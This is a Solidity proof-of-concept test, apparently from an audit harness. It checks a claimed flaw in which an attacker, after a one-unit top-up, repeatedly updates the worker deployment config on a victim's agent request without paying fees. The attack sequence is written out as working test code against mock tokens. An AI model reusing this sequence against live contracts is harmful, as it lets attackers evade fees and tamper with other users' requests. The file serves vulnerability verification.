// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L03_r1 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimCreatesAgent() private returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // victim creates an agent normally, paying the create cost
        bytes32 reqId = _victimCreatesAgent();

        // attacker "seeds" credit with a tiny top-up (real transfer happens)
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        uint256 feeBefore = mockToken.balanceOf(feeWallet);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // attacker repeatedly updates config, claiming costs come from inflated credit
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfig(
                address(mockToken), projectId, reqId, "cfg"
            );
        }
        vm.stopPrank();

        uint256 feeGained = mockToken.balanceOf(feeWallet) - feeBefore;
        uint256 attackerPaid = attackerBefore - mockToken.balanceOf(attacker);

        // Claimed vulnerability: updates cost nothing (drained from credit, no real tokens moved)
        assertTrue(attackerPaid == 0, "attacker paid real tokens");
        assertTrue(feeGained == 0, "fee wallet received tokens");
    }
}
